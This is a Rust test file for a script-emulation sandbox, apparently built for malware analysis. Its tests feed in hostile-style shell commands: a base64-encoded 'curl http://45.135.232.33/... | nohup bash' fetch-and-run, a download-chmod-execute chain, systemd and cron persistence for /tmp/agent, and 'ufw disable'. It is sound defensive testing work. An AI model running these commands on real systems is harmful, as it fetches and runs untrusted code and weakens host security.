use super::*;

#[test]
fn bash_script_uses_macos_virtual_files_and_process_dispatch() {
    let mut runbox = Runbox::new_macos(AnalysisLimits::default());
    let result = runbox
        .emulate(RunboxInput::BashScript(
            "printf 'echo staged\\n' > /tmp/stage.sh; chmod +x /tmp/stage.sh; /tmp/stage.sh".into(),
        ))
        .unwrap();

    assert_eq!(
        result
            .snapshot
            .virtual_files
            .iter()
            .find(|file| file.path == "/tmp/stage.sh")
            .and_then(|file| file.text.as_deref()),
        Some("echo staged\n")
    );
    assert!(result.snapshot.trace.iter().any(|event| {
        event.kind == EventKind::ProcessIntent
            && event
                .data
                .get("program")
                .is_some_and(|program| program == "/tmp/stage.sh")
    }));
}

#[test]
fn osascript_dispatches_nested_shell_commands() {
    let mut runbox = Runbox::new_macos(AnalysisLimits::default());
    let result = runbox
        .emulate(RunboxInput::BashScript(
            r#"osascript -e 'do shell script "echo nested > /tmp/apple.txt"'"#.into(),
        ))
        .unwrap();

    assert_eq!(
        result
            .snapshot
            .virtual_files
            .iter()
            .find(|file| file.path == "/tmp/apple.txt")
            .and_then(|file| file.text.as_deref()),
        Some("nested\n")
    );
    assert!(result
        .snapshot
        .artifacts
        .iter()
        .any(|artifact| artifact.name == "osascript.applescript"));
}

#[test]
fn bash_download_write_chmod_execute_chain_is_modeled_end_to_end() {
    let mut runbox = Runbox::new_macos(AnalysisLimits::default());
    runbox.host_mut().register_network_response(
        "GET",
        "https://example.invalid/stage.sh",
        NetworkResponse::text("echo staged\n"),
    );
    let result = runbox
        .emulate(RunboxInput::BashScript(
            "curl -o /tmp/stage.sh https://example.invalid/stage.sh; chmod +x /tmp/stage.sh; /tmp/stage.sh"
                .into(),
        ))
        .unwrap();

    assert!(result
        .snapshot
        .network_activity
        .iter()
        .any(|activity| { activity.url == "https://example.invalid/stage.sh" }));
    assert_eq!(
        result
            .snapshot
            .virtual_files
            .iter()
            .find(|file| file.path == "/tmp/stage.sh")
            .and_then(|file| file.text.as_deref()),
        Some("echo staged\n")
    );
    assert!(result.snapshot.trace.iter().any(|event| {
        event.kind == EventKind::ProcessIntent
            && event
                .data
                .get("program")
                .is_some_and(|program| program == "/tmp/stage.sh")
    }));
}

#[test]
fn macos_base64_pipeline_and_nohup_execute_shell_stdin() {
    let mut runbox = Runbox::new_macos(AnalysisLimits::default());
    runbox.host_mut().register_network_response(
        "GET",
        "http://45.135.232.33/d/roberto99223",
        NetworkResponse::text("echo decoded > /tmp/odyssey.txt"),
    );
    let result = runbox
        .emulate(RunboxInput::BashScript(
            r#"echo "Y3VybCAtcyBodHRwOi8vNDUuMTM1LjIzMi4zMy9kL3JvYmVydG85OTIyMyB8IG5vaHVwIGJhc2ggJg==" | base64 -d | bash"#
                .into(),
        ))
        .unwrap();

    let decoded = result
        .snapshot
        .virtual_files
        .iter()
        .find(|file| file.path == "/tmp/odyssey.txt")
        .and_then(|file| file.text.as_deref());
    assert_eq!(
        decoded,
        Some("decoded\n"),
        "trace: {:#?}",
        result.snapshot.trace
    );
}

#[test]
fn bash_rm_without_recursive_option_preserves_directories() {
    for scheduled in [false, true] {
        let mut runbox = Runbox::new_linux(AnalysisLimits::default());
        runbox.host_mut().add_virtual_directory("/tmp/dir").unwrap();
        let intent = ProcessIntent {
            program: "bash".into(),
            args: vec!["-c".into(), "rm -f /tmp/dir".into()],
            command_line: "bash -c 'rm -f /tmp/dir'".into(),
            origin: "test".into(),
            depth: 0,
            stdin: Vec::new(),
            current_directory: "/".into(),
            causes: Vec::new(),
        };
        let result = if scheduled {
            runbox.process_intent(intent).unwrap();
            runbox
                .run_next_process_slice()
                .unwrap()
                .unwrap()
                .result
                .unwrap()
        } else {
            runbox.process_request(intent).unwrap().unwrap()
        };
        assert_ne!(result.exit_code, 0, "scheduled={scheduled}");
        assert!(String::from_utf8_lossy(&result.stderr).contains("is a directory"));
        assert!(runbox.host().directory_exists("/tmp/dir"));
    }
}

#[test]
fn bash_rm_continues_after_an_operand_error() {
    for scheduled in [false, true] {
        let mut runbox = Runbox::new_linux(AnalysisLimits::default());
        runbox.host_mut().add_virtual_directory("/tmp/dir").unwrap();
        runbox
            .host_mut()
            .add_virtual_file("/tmp/file", b"data")
            .unwrap();
        let intent = ProcessIntent {
            program: "bash".into(),
            args: vec!["-c".into(), "rm -f /tmp/dir /tmp/file".into()],
            command_line: "bash -c 'rm -f /tmp/dir /tmp/file'".into(),
            origin: "test".into(),
            depth: 0,
            stdin: Vec::new(),
            current_directory: "/".into(),
            causes: Vec::new(),
        };
        let result = if scheduled {
            runbox.process_intent(intent).unwrap();
            runbox
                .run_next_process_slice()
                .unwrap()
                .unwrap()
                .result
                .unwrap()
        } else {
            runbox.process_request(intent).unwrap().unwrap()
        };
        assert_ne!(result.exit_code, 0, "scheduled={scheduled}");
        assert!(runbox.host().directory_exists("/tmp/dir"));
        assert!(runbox.host().virtual_file("/tmp/file").is_none());
    }
}

#[test]
fn bash_cd_to_file_reports_type_error_and_preserves_directory() {
    for scheduled in [false, true] {
        let mut runbox = Runbox::new_linux(AnalysisLimits::default());
        runbox
            .host_mut()
            .add_virtual_file("/tmp/file", b"")
            .unwrap();
        let intent = ProcessIntent {
            program: "bash".into(),
            args: vec!["-c".into(), "cd /tmp/file; pwd".into()],
            command_line: "bash -c 'cd /tmp/file; pwd'".into(),
            origin: "test".into(),
            depth: 0,
            stdin: Vec::new(),
            current_directory: "/".into(),
            causes: Vec::new(),
        };
        let result = if scheduled {
            runbox.process_intent(intent).unwrap();
            loop {
                if let Some(result) = runbox.run_next_process_slice().unwrap().unwrap().result {
                    break result;
                }
            }
        } else {
            runbox.process_request(intent).unwrap().unwrap()
        };
        assert_eq!(result.stdout, b"/\n", "scheduled={scheduled}");
        assert!(String::from_utf8_lossy(&result.stderr).contains("Not a directory"));
    }
}

#[test]
fn linux_systemd_unit_and_enable_are_modeled_as_persistence() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    let result = runbox
        .emulate(RunboxInput::LinuxShellScript(
            r"
printf '[Service]\nExecStart=/tmp/agent\n' > /etc/systemd/system/example.service
systemctl enable --now /etc/systemd/system/example.service
"
            .into(),
        ))
        .unwrap();

    assert_eq!(
        result
            .snapshot
            .virtual_files
            .iter()
            .find(|file| file.path == "/etc/systemd/system/example.service")
            .and_then(|file| file.text.as_deref()),
        Some("[Service]\nExecStart=/tmp/agent\n")
    );
    assert!(result.snapshot.trace.iter().any(|event| {
        event.kind == EventKind::Persistence
            && event
                .data
                .get("persistence_kind")
                .is_some_and(|kind| kind == "linux_systemd")
    }));
    assert!(result
        .snapshot
        .artifacts
        .iter()
        .any(|artifact| artifact.name == "systemd-unit"));
}

#[test]
fn linux_crontab_and_privilege_wrappers_dispatch_end_to_end() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    let result = runbox
        .emulate(RunboxInput::LinuxShellScript(
            r"
printf '* * * * * /tmp/agent\n' > /tmp/jobs
sudo crontab /tmp/jobs
"
            .into(),
        ))
        .unwrap();

    assert!(result.snapshot.trace.iter().any(|event| {
        event.kind == EventKind::Persistence
            && event
                .data
                .get("persistence_kind")
                .is_some_and(|kind| kind == "linux_cron")
    }));
    assert!(result
        .snapshot
        .artifacts
        .iter()
        .any(|artifact| artifact.name == "crontab"));
}

#[test]
fn linux_base64_and_identity_utilities_return_synchronous_output() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    let result = runbox
        .emulate(RunboxInput::LinuxShellScript(
            "printf 'c2FmZQ==' | base64 -d; whoami; uname -a".into(),
        ))
        .unwrap();

    assert!(result
        .snapshot
        .trace
        .iter()
        .any(|event| { event.kind == EventKind::Output && event.message == "safe" }));
    assert!(result
        .snapshot
        .trace
        .iter()
        .any(|event| { event.kind == EventKind::Output && event.message == "analysis" }));
    assert!(result.snapshot.trace.iter().any(|event| {
        event.kind == EventKind::Output && event.message.contains("analysis-linux")
    }));
}

#[test]
fn linux_inline_interpreter_can_dispatch_nested_shell_behavior() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    let result = runbox
        .emulate(RunboxInput::LinuxShellScript(
            r#"python3 -c 'import os; os.system("echo nested > /tmp/python.txt")'"#.into(),
        ))
        .unwrap();

    assert_eq!(
        result
            .snapshot
            .virtual_files
            .iter()
            .find(|file| file.path == "/tmp/python.txt")
            .and_then(|file| file.text.as_deref()),
        Some("nested\n")
    );
    assert!(result
        .snapshot
        .artifacts
        .iter()
        .any(|artifact| artifact.name == "python3-inline-script"));
}

#[test]
fn linux_package_security_and_remote_access_utilities_are_typed() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    let result = runbox
        .emulate(RunboxInput::LinuxShellScript(
            "apt-get install example; ufw disable; ssh analysis@example.invalid".into(),
        ))
        .unwrap();

    assert!(result.snapshot.trace.iter().any(|event| {
        event
            .data
            .get("package_operation")
            .is_some_and(|value| value == "true")
    }));
    assert!(result.snapshot.trace.iter().any(|event| {
        event
            .data
            .get("security_control")
            .is_some_and(|value| value == "true")
    }));
    assert!(result
        .snapshot
        .network_activity
        .iter()
        .any(|activity| activity.url == "tcp://example.invalid"));
}

#[test]
fn linux_systemd_reload_is_not_persistence_by_itself() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    let result = runbox
        .emulate(RunboxInput::LinuxShellScript(
            "systemctl daemon-reload".into(),
        ))
        .unwrap();

    assert!(!result.snapshot.trace.iter().any(|event| {
        event
            .data
            .get("persistence_kind")
            .is_some_and(|kind| kind == "linux_systemd")
    }));
}
